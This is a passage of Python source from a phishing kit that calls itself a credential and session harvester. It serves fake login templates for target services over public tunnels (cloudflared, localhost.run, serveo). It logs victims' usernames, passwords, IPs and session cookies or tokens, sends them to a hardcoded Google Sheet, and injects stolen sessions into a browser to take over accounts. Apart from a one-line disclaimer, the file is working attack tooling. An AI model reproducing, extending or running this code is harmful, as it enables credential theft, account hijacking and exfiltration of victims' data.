    for i in range(retries):
        try:
            req = urllib.request.Request(
                probe, headers={"User-Agent": _ua(), "Cache-Control": "no-cache"})
            with urllib.request.urlopen(req, timeout=10) as resp:
                if resp.status == 200 and resp.read(256).decode(
                        "utf-8", "replace").strip() == _RUN_TOKEN:
                    return True
        except Exception:
            pass
        if i < retries - 1:
            time.sleep(delay)
    return False


def start_tunnel(port):
    for fn in (start_tunnel_cloudflared, start_tunnel_localhost_run, start_tunnel_serveo):
        try:
            url, proc, msg = fn(port)
        except Exception as e:
            warn(f"{fn.__name__}: {type(e).__name__}: {e}")
            continue
        if url:
            spin("verifying tunnel reachability", 0.5)
            if verify_tunnel(url):
                ok(f"Tunnel verified via {msg}")
                return url, proc
            warn(f"Tunnel URL from {msg} not reachable externally, trying next...")
            _kill_tunnel(proc)
        else:
            warn(f"{fn.__name__}: {msg}")
    err("All tunnel providers failed. Check internet connection.")
    return None, None


LOG_MAX_BYTES = 16 * 1024 * 1024

GSHEET_CREDS_B64 = os.environ.get("GSHEET_CREDS_B64", "").strip()
GSHEET_ID        = "1BNgCKevZ69GprzZLrzf7U8-I--pCh1J43JV6KYMMHKs"
GSHEET_TAB       = "Sheet1"
_gsheet_lock     = threading.Lock()


def _load_gsheet_creds():
    if not GSHEET_CREDS_B64:
        return None
    from google.oauth2.service_account import Credentials

    raw_json = base64.b64decode(GSHEET_CREDS_B64).decode("utf-8")
    info_dict = json.loads(raw_json)
    scopes = ["https://www.googleapis.com/auth/spreadsheets"]
    return Credentials.from_service_account_info(info_dict, scopes=scopes)


def log_capture_gsheet(template, ip, ua, username, password, n, status, note, session):
    if not GSHEET_CREDS_B64:
        return

    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    cap_no = f"#{n:04d}"
    status_full = f"{status.upper()}  ({note})" if note else status.upper()
    device = parse_ua(ua)
    sess_str = (
        f"{session.get('kind', '?')} captured ({session.get('note', '')})"
        if session else ""
    )

    headers = [
        "Capture", "Time", "Template", "Status", "IP",
        "UA", "Device", "Username", "Password", "Session",
    ]
    row = [
        cap_no, now, template, status_full, ip,
        ua, device, username, password, sess_str,
    ]

    def _send():
        try:
            import gspread

            with _gsheet_lock:
                creds = _load_gsheet_creds()
                if creds is None:
                    return
                gc = gspread.authorize(creds)
                ws = gc.open_by_key(GSHEET_ID).worksheet(GSHEET_TAB)
                if not ws.row_values(1):
                    ws.append_row(headers, value_input_option="RAW")
                ws.append_row(row, value_input_option="RAW")
        except Exception as e:
            warn(f"gsheet sync error: {type(e).__name__}: {e}")

    threading.Thread(target=_send, daemon=True).start()


def log_capture(template, ip, ua, username, password, n, status, note, session):
    try:
        if LOG_FILE.exists() and LOG_FILE.stat().st_size > LOG_MAX_BYTES:
            LOG_FILE.replace(LOG_FILE.with_suffix(".log.1"))
    except Exception:
        pass
    try:
        now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write("═" * 76 + "\n")
            f.write(f"CAPTURE #{n:04d}  |  {now}\n")
            f.write("═" * 76 + "\n")
            f.write(f"Template : {template}\n")
            f.write(f"Status   : {status.upper()}  ({note})\n")
            f.write(f"IP       : {ip}\n")
            f.write(f"UA       : {ua}\n")
            f.write(f"Device   : {parse_ua(ua)}\n")
            f.write(f"Username : {username}\n")
            f.write(f"Password : {password}\n")
            if session:
                f.write(f"Session  : {session.get('kind','?')} captured ({session.get('note','')})\n")
            f.write("\n")
    except Exception:
        pass
    log_capture_gsheet(template, ip, ua, username, password, n, status, note, session)


STATUS_STYLES = {
    "valid":       (NEON_GRN,   "VALID"),
    "invalid":     (NEON_RED,   "INVALID"),
    "unverified":  (NEON_AMBER, "UNVERIFIED"),
    "unvalidated": (DIM_GRY,    "UNVALIDATED"),
}


def _row(label, value, value_col, width):
    room = width - len(label) - 6
    value = str(value)
    if len(value) > room > 3:
        value = value[:room - 1] + "…" if UNI else value[:room - 3] + "..."
    body = f"  {DIM_GRY}{label:<8}{RST}  {value_col}{value}{RST}"
    return panel_row(body, width)


def print_capture(template, ip, ua, username, password, n, status, note, session_saved):
    w    = ui_width()
    now  = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    tpl  = TEMPLATES.get(template, {}).get("display", template.upper())
    scol, slabel = STATUS_STYLES.get(status, (DIM_GRY, status.upper()))

    head = f" CAPTURE #{n:04d} "
    tail = f" {slabel} {G_DOT} {tpl} "
    fill = max(0, w - vis_len(head) - vis_len(tail) - 1)
    print()
    print(f"  {DEEP_RED}{G_TL}{G_H}{RST}{NEON_MAG}{BLD}{head}{RST}"
          f"{DEEP_RED}{G_H * fill}{RST}{scol}{BLD}{tail}{RST}{DEEP_RED}{G_TR}{RST}")

    print(_row("status", note or slabel.lower(), scol + BLD, w))
    print(_row("time",   now,                    DIM_WHT,    w))
    print(_row("ip",     ip,                     NEON_YEL,   w))
    print(_row("device", parse_ua(ua),           NEON_CYN,   w))
    print(panel_sep(w))
    print(_row("user",   username or "(empty)",  NEON_LIME + BLD, w))
    print(_row("pass",   password or "(empty)",  NEON_PINK + BLD, w))
    if session_saved:
        print(panel_sep(w))
        print(_row("session", f"{G_STAR} captured  {G_ARROW}  inject {n}",
                   NEON_PUR + BLD, w))
    print(panel_bottom(w))

    with _lock:
        totals = (f"total {_cap_count}  {G_DOT}  valid {_valid_cnt}  {G_DOT}  "
                  f"invalid {_invalid_cnt}  {G_DOT}  sessions {_session_cnt}")
    print(f"  {DIM_GRY}{LOG_FILE.name}  {G_DOT}  {totals}{RST}")
    print()


def write_stats():
    with _lock:
        payload = {
            "captures": _cap_count, "valid": _valid_cnt,
            "invalid":  _invalid_cnt, "sessions": _session_cnt,
            "visits":   _visit_cnt,
            "updated":  datetime.now(timezone.utc).isoformat(),
        }
    try:
        tmp = STATS_FILE.with_suffix(".json.tmp")
        tmp.write_text(json.dumps(payload, indent=2), encoding="utf-8")
        tmp.replace(STATS_FILE)
    except Exception:
        pass

def load_stats():
    global _cap_count, _valid_cnt, _invalid_cnt, _session_cnt, _visit_cnt
    if STATS_FILE.exists():
        try:
            d = json.loads(STATS_FILE.read_text())
            _cap_count   = int(d.get("captures", 0))
            _valid_cnt   = int(d.get("valid", 0))
            _invalid_cnt = int(d.get("invalid", 0))
            _session_cnt = int(d.get("sessions", 0))
            _visit_cnt   = max(_visit_cnt, int(d.get("visits", 0)))
        except Exception:
            pass
    try:
        highest = max((int(k) for k in _sessions if str(k).lstrip("-").isdigit()),
                      default=0)
        if highest > _cap_count:
            _cap_count = highest
    except Exception:
        pass


def info(msg): print(f"  {NEON_CYN}{BLD}{G_ARROW}{RST}  {DIM_WHT}{msg}{RST}")
def ok(msg):   print(f"  {NEON_GRN}{BLD}{G_OK}{RST}  {NEON_GRN}{msg}{RST}")
def err(msg):  print(f"  {NEON_RED}{BLD}{G_BAD}{RST}  {NEON_RED}{msg}{RST}")
def warn(msg): print(f"  {NEON_AMBER}{BLD}{G_WARN}{RST}  {NEON_AMBER}{msg}{RST}")
def star(msg): print(f"  {NEON_PUR}{BLD}{G_STAR}{RST}  {NEON_PUR}{msg}{RST}")

def prompt(text):
    sys.stdout.write(f"  {NEON_MAG}{BLD}{G_ARROW}{RST}  {DIM_WHT}{text}{RST} ")
    sys.stdout.flush()
    try: return input().strip()
    except (EOFError, KeyboardInterrupt): return ""

def spin(msg, duration=0.9):
    if not sys.stdout.isatty(): return
    steps = max(1, int(duration / 0.08))
    for i in range(steps):
        col = GRAD[i % len(GRAD)]
        sys.stdout.write(f"\r  {col}{SPINNER[i % len(SPINNER)]}{RST}  {DIM_WHT}{msg}...{RST}  ")
        sys.stdout.flush(); time.sleep(0.08)
    sys.stdout.write(f"\r  {NEON_GRN}{BLD}{G_OK}{RST}  {NEON_GRN}{msg}{RST}" + " " * 24 + "\n")
    sys.stdout.flush()

def progress_line(msg, done, total):
    if not sys.stdout.isatty():
        return
    bar = progress_bar(done, total)
    sizes = f"{human_bytes(done)} / {human_bytes(total)}" if total else human_bytes(done)
    sys.stdout.write(f"\r  {NEON_CYN}{G_ARROW}{RST}  {DIM_WHT}{msg}{RST}  "
                     f"{bar}  {DIM_GRY}{sizes}{RST}   ")
    sys.stdout.flush()

def progress_done(msg):
    if sys.stdout.isatty():
        sys.stdout.write(f"\r  {NEON_GRN}{BLD}{G_OK}{RST}  {NEON_GRN}{msg}{RST}"
                         + " " * 48 + "\n")
        sys.stdout.flush()
    else:
        ok(msg)

def clipboard(text):
    try:
        if PLATFORM == "termux" and shutil.which("termux-clipboard-set"):
            subprocess.Popen(["termux-clipboard-set"], stdin=subprocess.PIPE).communicate(text.encode()); return True
        if os.name == "nt":
            subprocess.Popen(["clip"], stdin=subprocess.PIPE).communicate(text.encode("utf-8")); return True
        if shutil.which("xclip"):
            subprocess.Popen(["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE).communicate(text.encode()); return True
        if shutil.which("xsel"):
            subprocess.Popen(["xsel", "--clipboard", "--input"], stdin=subprocess.PIPE).communicate(text.encode()); return True
        if shutil.which("pbcopy"):
            subprocess.Popen(["pbcopy"], stdin=subprocess.PIPE).communicate(text.encode()); return True
    except Exception: pass
    return False


LOGO_WIDE = [
    r" ██╗   ██╗███████╗███╗   ██╗██████╗ ██╗  ██╗██╗███████╗██╗  ██╗",
    r" ██║   ██║██╔════╝████╗  ██║██╔══██╗██║  ██║██║██╔════╝██║  ██║",
    r" ██║   ██║█████╗  ██╔██╗ ██║██████╔╝███████║██║███████╗███████║",
    r" ╚██╗ ██╔╝██╔══╝  ██║╚██╗██║██╔═══╝ ██╔══██║██║╚════██║██╔══██║",
    r"  ╚████╔╝ ███████╗██║ ╚████║██║     ██║  ██║██║███████║██║  ██║",
    r"   ╚═══╝  ╚══════╝╚═╝  ╚═══╝╚═╝     ╚═╝  ╚═╝╚═╝╚══════╝╚═╝  ╚═╝",
]
LOGO_COMPACT = [
    r" _   _ ___ _  _ ___ _  _ ___ ___ _  _ ",
    r"| | | | __| \| | _ \ || |_ _/ __| || |",
    r"| |_| | _|| .` |  _/ __ || |\__ \ __ |",
    r" \___/|___|_|\_|_| |_||_|___|___/_||_|",
]


def banner():
    w = ui_width()
    cols = w + 4
    print()

    logo = LOGO_WIDE if (UNI and cols >= 70) else LOGO_COMPACT
    pad = " " * max(0, (cols - len(logo[0])) // 2)
    for i, line in enumerate(logo):
        print(f"{pad}{GRAD[i % len(GRAD)]}{BLD}{line}{RST}")

    print()
    tag = f"{G_SHADE} CRED + SESSION HARVESTER {G_SHADE}"
    tpad = " " * max(0, (cols - vis_len(tag)) // 2)
    print(f"{tpad}{NEON_MAG}{BLD}{tag}{RST}")

    tpl_c  = len(available_templates())
    auth_c = sum(1 for t in TEMPLATES.values() if t.get("auth"))
    inj_c  = sum(1 for t in TEMPLATES.values() if t.get("inject") == "browser")
    meta = (f"v{VERSION}  {G_DOT}  @venexy  {G_DOT}  {tpl_c} templates  "
            f"{G_DOT}  {auth_c} validators  {G_DOT}  {inj_c} inject")
    if vis_len(meta) > cols - 2:
        meta = f"v{VERSION} {G_DOT} {tpl_c} tpl {G_DOT} {auth_c} val {G_DOT} {inj_c} inj"
    mpad = " " * max(0, (cols - vis_len(meta)) // 2)
    print(f"{mpad}{DIM_GRY}{meta}{RST}")
    print()
    print(f"  {DEEP_RED}{rule(w)}{RST}")
    print(f"  {NEON_AMBER}{BLD}{G_WARN}{RST}  {NEON_AMBER}Authorized security testing only. "
          f"Unauthorized use is illegal.{RST}")
    print()


def template_picker():
    tpls = available_templates()
    if not tpls: err("No templates found."); return None

    w = ui_width()
    desc_w = max(10, w - 42)

    print(panel_top("TEMPLATES", w))
    print(panel_row(f"  {DIM_WHT}pick a target service  {G_DOT}  "
                    f"{len(tpls)} available{RST}", w))
    print(panel_sep(w))

    for i, key in enumerate(tpls, 1):
        meta = TEMPLATES[key]
        tags = []
        if meta.get("auth"):                tags.append(f"{NEON_GRN}{G_DOT}val{RST}")
        if meta.get("inject") == "browser": tags.append(f"{NEON_PUR}{G_STAR}session{RST}")
        if meta.get("inject") == "oauth":   tags.append(f"{NEON_CYN}{G_STAR}oauth{RST}")
        tag_str = " ".join(tags)

        num_s  = f"[{i:02d}]"
        name_s = meta["display"][:11]
        desc_s = meta["desc"][:desc_w]
        left = (f"  {NEON_MAG}{BLD}{num_s}{RST}"
                f"  {NEON_CYN}{BLD}{name_s:<11}{RST}"
                f"  {DIM_WHT}{desc_s:<{desc_w}}{RST}")
        gap = " " * max(1, w - vis_len(left) - vis_len(tag_str) - 1)
        print(panel_row(f"{left}{gap}{tag_str} ", w))

    print(panel_bottom(w))
    print()
    raw = prompt(f"select template [1-{len(tpls)}]:")
    if not raw: return None
    try:
        idx = int(raw) - 1
        if 0 <= idx < len(tpls): return tpls[idx]
    except ValueError:
        name = raw.lower()
        if name in tpls: return name
    err("invalid selection.")
    return None


def mode_picker():
    w = ui_width()
    print(panel_top("SERVER MODE", w))
    print(panel_row(f"  {DIM_WHT}where the phishing URL will be reachable{RST}", w))
    print(panel_sep(w))
    modes = [
        ("1", "LOCALHOST", "this machine only (testing)", NEON_GRN),
        ("2", "LAN",       "local network devices",       NEON_AMBER),
        ("3", "WAN",       "public internet via tunnel",  NEON_MAG),
    ]
    for num, name, desc, col in modes:
        print(panel_row(
            f"  {NEON_MAG}{BLD}[{num}]{RST}"
            f"  {col}{BLD}{name:<10}{RST}"
            f"  {DIM_WHT}{desc}{RST}", w))
    print(panel_bottom(w))
    print()
    raw = prompt("select mode [1/2/3 or Enter=WAN]:")
    if raw in ("", "3", "wan", "w"):   return "wan"
    if raw in ("1", "localhost", "l"): return "localhost"
    if raw in ("2", "lan"):            return "lan"
    err("invalid mode.")
    return None


def _tunnel_watchdog(proc, url, stop_evt, provider="tunnel"):
    def _watch():
        while not stop_evt.is_set():
            if proc.poll() is not None:
                if stop_evt.is_set():
                    return
                print()
                warn(f"{provider} tunnel exited (code {proc.returncode}): "
                     f"the public URL is now DEAD")
                print(f"  {DIM_WHT}  local server is still up on this machine. "
                      f"Ctrl+C and relaunch to get a new link.{RST}")
                print()
                return
            stop_evt.wait(3)
    t = threading.Thread(target=_watch, daemon=True)
    t.start()
    return t


def _inject_watch_loop(stop_evt, serve_thread):
    interactive = sys.stdin.isatty() and AUTO_INJECT != "never"

    while not stop_evt.is_set() and serve_thread.is_alive():
        try:
            cap_id = _inject_q.get(timeout=0.4)
        except queue.Empty:
            continue
        except Exception:
            break

        sess = _sessions.get(str(cap_id))
        if not sess:
            continue

        if AUTO_INJECT == "always":
            answer = "y"
        elif not interactive:
            print(f"  {NEON_PUR}{BLD}{G_STAR}{RST}  {NEON_PUR}session #{cap_id} ready {G_ARROW} "
                  f"run 'inject {cap_id}' to open it{RST}")
            continue
        else:
            print()
            print(f"  {NEON_PUR}{BLD}{G_STAR} LIVE SESSION CAPTURED{RST}  "
                  f"{DIM_WHT}#{cap_id}  ·  {sess.get('kind','?')}  ·  "
                  f"{TEMPLATES.get(sess.get('template',''), {}).get('display', '?')}{RST}")
            answer = prompt("inject into a browser now? [Y/n]:").lower()

        if answer in ("", "y", "yes"):
            try:
                cmd_inject(cap_id)
            except Exception as e:
                err(f"inject failed: {type(e).__name__}: {e}")
        else:
            info(f"skipped, 'inject {cap_id}' will open it later")
        print(f"  {NEON_CYN}{SPINNER[0]}{RST}  {DIM_GRY}listening for captures  {G_DOT}  CTRL+C to stop{RST}")
        print()

    serve_thread.join()


def launch(template_key, mode, port):
    tdir = TEMPLATE_ROOT / template_key
    if not (tdir / "index.html").is_file():
        err(f"Template '{template_key}' missing index.html"); return

    meta = TEMPLATES.get(template_key, {})
    redirect = meta.get("redirect", "https://www.google.com")

    bind = "0.0.0.0" if mode == "lan" else "127.0.0.1"
    handler = type("H", (Handler,), {
        "template_dir": tdir, "template_key": template_key, "redirect_url": redirect,
    })

    try:
        httpd = Server((bind, port), handler)
    except OSError as e:
        err(f"cannot bind port {port}: {e}"); return

    serve_thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    serve_thread.start()

    tunnel_proc = None
    display_url = f"http://127.0.0.1:{port}/"

    if mode == "lan":
        display_url = f"http://{lan_ip()}:{port}/"
    elif mode == "wan":
        tunnel_url, tunnel_proc = start_tunnel(port)
        if not tunnel_url:
            httpd.shutdown(); serve_thread.join(timeout=5)
            httpd.server_close(); return
        display_url = tunnel_url

    tpl_disp = meta.get("display", template_key.upper())
    inj = meta.get("inject")
    inject_badge = ""
    if inj == "browser": inject_badge = f"  {NEON_PUR}{BLD}{G_STAR}{RST}  {NEON_PUR}session capture + browser inject enabled{RST}"
    elif inj == "oauth": inject_badge = f"  {NEON_CYN}{BLD}{G_STAR}{RST}  {NEON_CYN}OAuth token capture enabled{RST}"

    w = ui_width()
    print()
    print(f"  {NEON_GRN}{BLD}{G_OK}{RST}  {NEON_GRN}{BLD}SERVER LIVE{RST}"
          f"  {DIM_GRY}{G_DOT}{RST}  {NEON_CYN}{tpl_disp}{RST}"
          f"  {DIM_GRY}{G_DOT}{RST}  {NEON_MAG}{mode.upper()}{RST}")
    if inject_badge: print(inject_badge)
    print()

    deco = f" {G_LEAD} {display_url} {G_TRAIL} "
    inner = min(w, max(vis_len(deco) + 8, 40))
    bar = G_HEAVY * inner
    slack = max(0, inner - vis_len(deco))
    upad, rpad = slack // 2, slack - slack // 2
    print(f"  {NEON_MAG}{BLD}{G_RTL}{bar}{G_RTR}{RST}")
    print(f"  {NEON_MAG}{BLD}{G_V}{RST}{' ' * upad}"
          f" {NEON_MAG}{G_LEAD}{RST} {NEON_YEL}{BLD}{display_url}{RST} "
          f"{NEON_MAG}{G_TRAIL}{RST} "
          f"{' ' * rpad}{NEON_MAG}{BLD}{G_V}{RST}")
    print(f"  {NEON_MAG}{BLD}{G_RBL}{bar}{G_RBR}{RST}")
    print()

    if clipboard(display_url): info("URL copied to clipboard")
    print(f"  {DIM_GRY}  {LOG_FILE.name}  {G_DOT}  {SESSIONS_FILE.name}"
          f"  {G_DOT}  {VISITS_FILE.name}{RST}")
    print()
    print(f"  {NEON_CYN}{SPINNER[0]}{RST}  {DIM_GRY}listening for captures"
          f"  {G_DOT}  CTRL+C to stop{RST}")
    print()

    stop_evt = threading.Event()
    def _stop(sig=None, frame=None):
        if not stop_evt.is_set():
            stop_evt.set()
            print(f"\n  {NEON_AMBER}{BLD}{G_WARN}{RST}  {NEON_AMBER}shutting down...{RST}")
            httpd.shutdown()
    prev_sigint = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, _stop)

    if tunnel_proc is not None:
        _tunnel_watchdog(tunnel_proc, display_url, stop_evt, mode.upper())

    try:
        _inject_watch_loop(stop_evt, serve_thread)
    finally:
        try: signal.signal(signal.SIGINT, prev_sigint)
        except Exception: pass
        try: httpd.server_close()
        except Exception: pass
        _kill_tunnel(tunnel_proc)

    with _lock:
        total, v, iv, se, vis = _cap_count, _valid_cnt, _invalid_cnt, _session_cnt, _visit_cnt
    print()
    print(f"  {DIM_GRY}session end  {G_DOT}  visits {vis}  {G_DOT}  captures {total}  {G_DOT}  valid {v}  {G_DOT}  invalid {iv}  {G_DOT}  sessions {se}{RST}")
    if se > 0:
        print(f"  {NEON_PUR}{BLD}{G_STAR}{RST}  {NEON_PUR}sessions available {G_DOT} 'sessions' to list {G_DOT} 'inject <id>' to open{RST}")
    print()


def cmd_sessions():
    if not _sessions:
        print(f"\n  {DIM_GRY}no sessions captured yet.{RST}\n")
        return
    w = ui_width()
    note_w = max(12, w - 44)
    print()
    print(section("CAPTURED SESSIONS", w, NEON_PUR))
    print()
    def _sid_order(item):
        k = str(item[0])
        return (0, int(k)) if k.lstrip("-").isdigit() else (1, 0)

    for sid, s in sorted(_sessions.items(), key=_sid_order):
        kind = s.get("kind", "")
        if kind == "cookies":
            kind_s = f"{NEON_GRN}cookies({len(s.get('data') or [])}){RST}"
        elif kind == "token":
            kind_s = f"{NEON_YEL}token{RST}"
        elif kind == "oauth":
            kind_s = f"{NEON_CYN}oauth{RST}"
        else:
            kind_s = f"{DIM_GRY}{kind or '?'}{RST}"
        tkey = s.get("template", "")
        tpl = TEMPLATES.get(tkey, {}).get("display", tkey.upper() or "?")
        kpad = " " * max(1, 16 - vis_len(kind_s))
        print(f"    {NEON_MAG}{BLD}[{sid:>3}]{RST}  {NEON_CYN}{tpl:<11}{RST}  "
              f"{kind_s}{kpad}{DIM_WHT}{s.get('note','')[:note_w]}{RST}")
    print()
    print(f"    {DIM_GRY}{G_ARROW} inject <id>{RST}  {DIM_WHT}open a browser with that session{RST}")
    print()


def cmd_inject(cap_id):
    sid = str(cap_id)
    if sid not in _sessions:
        err(f"no session for capture #{cap_id}")
        return
    sess = _sessions[sid]
    if not sess.get("url"):
        err(f"session #{cap_id} has no URL recorded")
        return
    info(f"injecting session #{cap_id}  ({sess.get('kind','?')} → {sess['url']})")
    spin("preparing browser profile", 0.8)

    tried = []
    chrome = find_chrome()
    if not chrome and sess.get("kind") == "cookies":
        info("no Chrome found, fetching the portable one (cookie injection needs it)")
        chrome = ensure_portable_browser()
    if chrome:
        ok_launch, msg = inject_chrome(sess)
        tried.append(("chrome", ok_launch, msg))
        if ok_launch:
            ok(f"[chrome]   {msg}")
            _inject_hint(sess)
            return
    if find_firefox():
        if sess.get("kind") == "cookies":
            warn("falling back to Firefox, it cannot load seeded cookies, "
                 "so the session will NOT be logged in")
        ok_launch, msg = inject_firefox(sess)
        tried.append(("firefox", ok_launch, msg))
        if ok_launch:
            ok(f"[firefox]  {msg}")
            _inject_hint(sess)
            return

    err("no browser could be launched")
    for name, _, m in tried:
        print(f"    {DIM_GRY}{name}: {m}{RST}")
    if not tried:
        print(f"  {DIM_WHT}  install Firefox or Chrome, or use session data from {SESSIONS_FILE.name} manually{RST}")


def _inject_hint(sess):
    if sess.get("kind") == "cookies":
        print(f"  {DIM_WHT}  browser should load the logged-in session automatically{RST}")
    elif sess.get("kind") == "token":
        print(f"  {DIM_WHT}  browser bootstraps localStorage token then navigates{RST}")
    elif sess.get("kind") == "oauth":
        print(f"  {DIM_WHT}  OAuth tokens are in sessions.json for API use{RST}")


LINUX_PKG_MANAGERS = [
    ("apt-get", "sudo apt-get install -y {pkgs}"),
    ("apt",     "sudo apt install -y {pkgs}"),
    ("dnf",     "sudo dnf install -y {pkgs}"),
    ("pacman",  "sudo pacman -S --noconfirm {pkgs}"),
    ("zypper",  "sudo zypper install -y {pkgs}"),
    ("apk",     "sudo apk add {pkgs}"),
]


def _pkg_manager():
    for exe, tmpl in LINUX_PKG_MANAGERS:
        if shutil.which(exe):
            return exe, tmpl
    return None, None


def _find_ssh():
    found = _which("ssh")
    if found:
        return found
    win = r"C:\Windows\System32\OpenSSH\ssh.exe"
    if IS_WINDOWS and os.path.exists(win):
        return win
    return None


def _install_hint(what):
    if IS_TERMUX:
        return {"ssh": "pkg install -y openssh",
                "browser": "no desktop browser on Android, inject unsupported",
                "cloudflared": "pkg install -y cloudflared  (or auto-downloads)"}.get(what, "")
    if IS_WINDOWS:
        if shutil.which("winget"):
            return {"ssh": "winget install Microsoft.OpenSSH.Beta",
                    "browser": "winget install Google.Chrome",
                    "cloudflared": "winget install Cloudflare.cloudflared"}.get(what, "")
        return {"ssh": "Settings > Apps > Optional features > OpenSSH Client",
                "browser": "https://www.google.com/chrome/",
                "cloudflared": "auto-downloads on first WAN launch"}.get(what, "")
    if PLATFORM == "macos":
        return {"ssh": "built in",
                "browser": "brew install --cask google-chrome",
                "cloudflared": "brew install cloudflared"}.get(what, "")
    exe, tmpl = _pkg_manager()
    if not exe:
        return {"browser": "install Chrome or Firefox from your distro",
                "ssh": "install the openssh client",
                "cloudflared": "auto-downloads on first WAN launch"}.get(what, "")
    pkgs = {"ssh": "openssh-client" if exe in ("apt", "apt-get") else "openssh",
            "browser": "chromium" if exe != "apt-get" else "chromium-browser"}.get(what)
    if not pkgs:
        return "auto-downloads on first WAN launch"
    return tmpl.format(pkgs=pkgs)


def bootstrap_dependencies(auto=False):
    results = []

    results.append(("python", True, f"{sys.version.split()[0]} ({PLATFORM}/{ARCH})", ""))

    cf = get_cloudflared_path()
    results.append(("cloudflared", bool(cf), cf or "not found",
                    "" if cf else _install_hint("cloudflared")))

    ssh = _find_ssh()
    results.append(("ssh", bool(ssh), ssh or "not found",
                    "" if ssh else _install_hint("ssh")))

    sys_chrome = find_chrome(allow_bundled=False)
    bundled    = _bundled_chrome_binary()
    ff         = find_firefox()
    browser    = sys_chrome or bundled or ff
    detail = "none"
    if sys_chrome:   detail = f"system: {sys_chrome}"
    elif bundled:    detail = f"bundled: {bundled}"
    elif ff:         detail = f"firefox: {ff}"
    results.append(("browser", bool(browser), detail,
                    "" if browser else _install_hint("browser")))

    cb = (_which("xclip") or _which("xsel") or _which("pbcopy") or
          _which("clip") or _which("termux-clipboard-set"))
    results.append(("clipboard", bool(cb), cb or "not found", ""))

    if IS_TERMUX:
        storage = os.path.isdir(os.path.expanduser("~/storage"))
        results.append(("termux storage", storage,
                        "ready" if storage else "not set up",
                        "" if storage else "termux-setup-storage"))

    if auto:
        if not cf:
            install_cloudflared()
        if IS_TERMUX and not ssh and _which("pkg"):
            info("installing openssh via pkg...")
            try:
                subprocess.run(["pkg", "install", "-y", "openssh"],
                               timeout=300, capture_output=True)
            except Exception:
                pass

    return results


def cmd_deps():
    print()
    print(section("DEPENDENCIES", ui_width(), NEON_CYN))
    print(f"    {DIM_GRY}{PLATFORM}/{ARCH}  {G_DOT}  runtime: {BUNDLE_DIR.name}/{RST}")
    print()
    rows = bootstrap_dependencies(auto=False)
    missing_required = []
    for name, present, detail, fix in rows:
        mark = f"{NEON_GRN}{BLD}{G_OK}{RST}" if present else f"{NEON_AMBER}{BLD}{G_BAD}{RST}"
        col  = NEON_GRN if present else NEON_AMBER
        print(f"    {mark}  {DIM_WHT}{name:<16}{RST}{col}{detail}{RST}")
        if not present and fix:
            print(f"       {DIM_GRY}{fix}{RST}")
            missing_required.append(name)
    print()

    if not any(n == "cloudflared" and p for n, p, _, _ in rows):
        if prompt("download cloudflared now? [y/N]:").lower() in ("y", "yes"):
            install_cloudflared()
            print()

    has_browser = any(n == "browser" and p for n, p, _, _ in rows)
    if not has_browser:
        if CFT_PLATFORMS.get((PLATFORM, ARCH)):
            warn("no browser found, session inject needs one.")
            if prompt("download portable Chromium (~150 MB)? [y/N]:").lower() in ("y", "yes"):
                ensure_portable_browser()
                print()
        else:
            warn(_install_hint("browser"))
    else:
        if CFT_PLATFORMS.get((PLATFORM, ARCH)) and not _bundled_chrome_binary():
            print(f"  {DIM_GRY}  'deps portable' fetches a bundled Chromium so the "
                  f"folder is fully self-contained{RST}")
    print()


def cmd_doctor():
    print()
    print(section("ENVIRONMENT DOCTOR", ui_width(), NEON_CYN))
    print()
    print(f"    {DIM_WHT}platform       {RST}{NEON_CYN}{PLATFORM} / {ARCH}{RST}")
    print(f"    {DIM_WHT}python         {RST}{NEON_CYN}{sys.version.split()[0]}{RST}")
    print(f"    {DIM_WHT}base dir       {RST}{NEON_CYN}{BASE_DIR}{RST}")
    if BUNDLE_DIR.is_dir():
        print(f"    {DIM_WHT}runtime        {RST}{NEON_CYN}{BUNDLE_DIR} "
              f"{DIM_GRY}({_human(_dir_size(BUNDLE_DIR))}){RST}")
    else:
        print(f"    {DIM_WHT}runtime        {RST}{DIM_GRY}empty, nothing downloaded yet{RST}")
    print()
    print(section("DEPENDENCIES", ui_width(), NEON_CYN))

    def row(label, path, warn_if_missing):
        if path:
            print(f"    {NEON_GRN}{BLD}{G_OK}{RST}  {DIM_WHT}{label:<16}{RST}{NEON_GRN}{path}{RST}")
            return True
        else:
            col = NEON_AMBER if warn_if_missing else DIM_GRY
            print(f"    {col}{BLD}{G_BAD}{RST}  {DIM_WHT}{label:<16}{RST}{col}not found{RST}")
            return False

    cf = get_cloudflared_path()
    cf_ok = row("cloudflared", cf, True)
    if not cf_ok:
        print(f"       {DIM_GRY}auto-downloads on first WAN launch{RST}")

    ff = find_firefox()
    ff_ok = row("firefox", ff, False)

    sys_chrome = find_chrome(allow_bundled=False)
    bundled    = _bundled_chrome_binary()
    ch_ok = row("chrome/chromium", sys_chrome, False)
    row("portable chrome", bundled, False)
    if not bundled and not sys_chrome and CFT_PLATFORMS.get((PLATFORM, ARCH)):
        print(f"       {DIM_GRY}'deps' downloads a portable one (~150 MB){RST}")

    ch_ok = ch_ok or bool(bundled)

    if ff_ok or ch_ok:
        chosen = sys_chrome or bundled or ff
        kind = ("system chrome" if sys_chrome else
                "bundled chromium" if bundled else "system firefox")
        print(f"    {DIM_WHT}  inject uses     {RST}{NEON_CYN}{kind}{RST} {DIM_GRY}{chosen}{RST}")
    else:
        print()
        print(f"    {NEON_AMBER}{BLD}{G_WARN}{RST}  {NEON_AMBER}no browser for session inject.{RST}")
        print(f"       {DIM_WHT}{_install_hint('browser')}{RST}")

    cb = (_which("xclip") or _which("xsel") or _which("pbcopy") or
          _which("clip") or _which("termux-clipboard-set"))
    row("clipboard", cb, False)

    row("ssh (serveo)", _find_ssh(), False)

    print()
    print(section("TEMPLATES", ui_width(), NEON_CYN))
    tpls = available_templates()
    print(f"    {DIM_WHT}found          {RST}{NEON_CYN}{len(tpls)}{RST}")
    missing = [t for t in TEMPLATES if t not in tpls]
    if missing:
        print(f"    {NEON_AMBER}missing files  {RST}{', '.join(missing)}")
    print()
    print(section("CAPABILITIES", ui_width(), NEON_CYN))
    print(f"    {DIM_WHT}  localhost mode    {RST}{NEON_GRN}{G_OK}{RST}")
    print(f"    {DIM_WHT}  LAN mode          {RST}{NEON_GRN}{G_OK}{RST}")
